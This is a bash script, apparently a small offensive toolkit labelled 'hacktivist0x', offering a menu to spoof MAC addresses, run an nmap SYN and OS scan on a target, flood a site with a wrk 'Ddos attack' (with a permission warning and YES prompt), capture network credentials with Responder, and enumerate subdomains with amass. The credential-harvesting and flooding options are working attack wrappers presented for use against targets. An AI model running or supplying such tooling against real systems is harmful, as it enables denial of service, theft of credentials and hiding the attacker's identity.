#!/bin/bash

GREEN=$(tput setaf 2 2>/dev/null || printf "")
RESET=$(tput sgr0 2>/dev/null || printf "")

clear
if command -v figlet >/dev/null 2>&1; then
  figlet -c "hacktivist0x"
else
  echo "=== hacktivist0x ==="
fi

echo
echo "${GREEN}Starting tool...${RESET}"
echo
echo "1: Change MAC address"
echo "2: Scan Site"
echo "3: Ddos attack (USE ONLY WITH PERMISSION)"
echo "4: Search Target's Cridential"
echo "5: Search Site's all Subdomain"
read -p "Select Tool: " selection

if [ "$selection" -eq 1 ] 2>/dev/null; then
    echo "Select selection method"
    echo "r1: Random Mac Address "
    echo "r2: Select Mac address"
    read -p "Write your choice (r1/r2): " r
    read -p "Select your interface (Example: wlan0, eth0) --> : " intr

    if [ -z "$intr" ]; then
        echo "Interface empty. Exiting."
        exit 1
    fi

    if [ "$r" = "r1" ]; then
        oct1=$(printf '%02x' $((RANDOM % 256)))
        oct2=$(printf '%02x' $((RANDOM % 256)))
        oct3=$(printf '%02x' $((RANDOM % 256)))
        oct4=$(printf '%02x' $((RANDOM % 256)))
        oct5=$(printf '%02x' $((RANDOM % 256)))
        oct6=$(printf '%02x' $((RANDOM % 256)))
        newmac="${oct1}:${oct2}:${oct3}:${oct4}:${oct5}:${oct6}"

        echo "[*] Setting random MAC: $newmac on $intr"
        sudo ip link set dev "$intr" down
        sudo ip link set dev "$intr" address "$newmac"
        sudo ip link set dev "$intr" up

    elif [ "$r" = "r2" ]; then
        read -p "Enter the MAC address you want (format aa:bb:cc:dd:ee:ff): " add
        if [[ ! "$add" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
            echo "Invalid MAC format."
            exit 1
        fi
        echo "[*] Setting MAC: $add on $intr"
        sudo ip link set dev "$intr" down
        sudo ip link set dev "$intr" address "$add"
        sudo ip link set dev "$intr" up
    else
        echo "Unknown choice."
        exit 1
    fi

    echo "Current link info for $intr:"
    ip link show "$intr"

elif [ "$selection" -eq 3 ] 2>/dev/null; then
    echo "=== WRK load test (use only with explicit permission) ==="
    read -p "Get Target Domain (e.g. https://example.com): " target
    read -p "How many concurrent connections? (e.g. 400): " req
    read -p "How many threads? (e.g. 12): " thread
    read -p "How long? (e.g. 30s or 1m): " t

    if [ -z "$target" ] || [ -z "$req" ] || [ -z "$thread" ] || [ -z "$t" ]; then
        echo "Missing parameters."
        exit 1
    fi

    if ! command -v wrk >/dev/null 2>&1; then
        echo "wrk is not installed. Install it first."
        exit 1
    fi

    echo "[*] Running: wrk -t${thread} -c${req} -d${t} ${target}"
    echo "WARNING: Do not run against third-party servers without permission!"
    read -p "Type YES to continue: " confirm
    if [ "$confirm" != "YES" ]; then
        echo "Aborted by user."
        exit 0
    fi

    wrk -t"$thread" -c"$req" -d"$t" "$target"
elif [ "$selection" -eq 2 ]
then 
	read -p "Please Enter Site's Domain or Ip: " ippp

	if [ -z "$ippp" ]; then
	    echo "use: $0 domain.com"
	    exit 1
	fi

	domain=$ippp
	echo "[+] Domain: $domain"

	ipp=$(ping -c 1 $domain | head -n 1 | grep -oP '\(\K[^\)]+')

	if [ -z "$ipp" ]; then
	    echo "Error getting IP address!"
	    exit 1
	fi

	echo "[+] IP address: $ipp"

	echo "[*] working..."
	nmap -sS -sV -Pn -O $ipp




elif [ "$selection" -eq 4 ]
then
    read -p "Please Enter your Network Interface: " interface
    if [ -z "$interface" ]
    then
        echo "Interface empty. Exiting."
        exit 1
    fi

    interface=${interface,,}

    if [ "$interface" = "wlan0" ] || [[ "$interface" =~ ^wlan ]]; then
        echo "[*] Using interface: $interface"
        sudo systemctl stop smbd nmbd apache2
        sudo responder -I "$interface" -w -d -v
    elif [ "$interface" = "eth0" ] || [[ "$interface" =~ ^eth ]]; then
        echo "[*] Using interface: $interface"
        sudo systemctl stop smbd nmbd apache2
        sudo responder -I "$interface" -w -d -v
    else
        echo "Sorry I didn't understand: '$interface'"
        exit 1
    fi
elif [ "$selection" -eq 5 ]
then
	read -p "Please Enter Site's name , example.com: " site
	amass enum -d $site
fi
echo "Done."

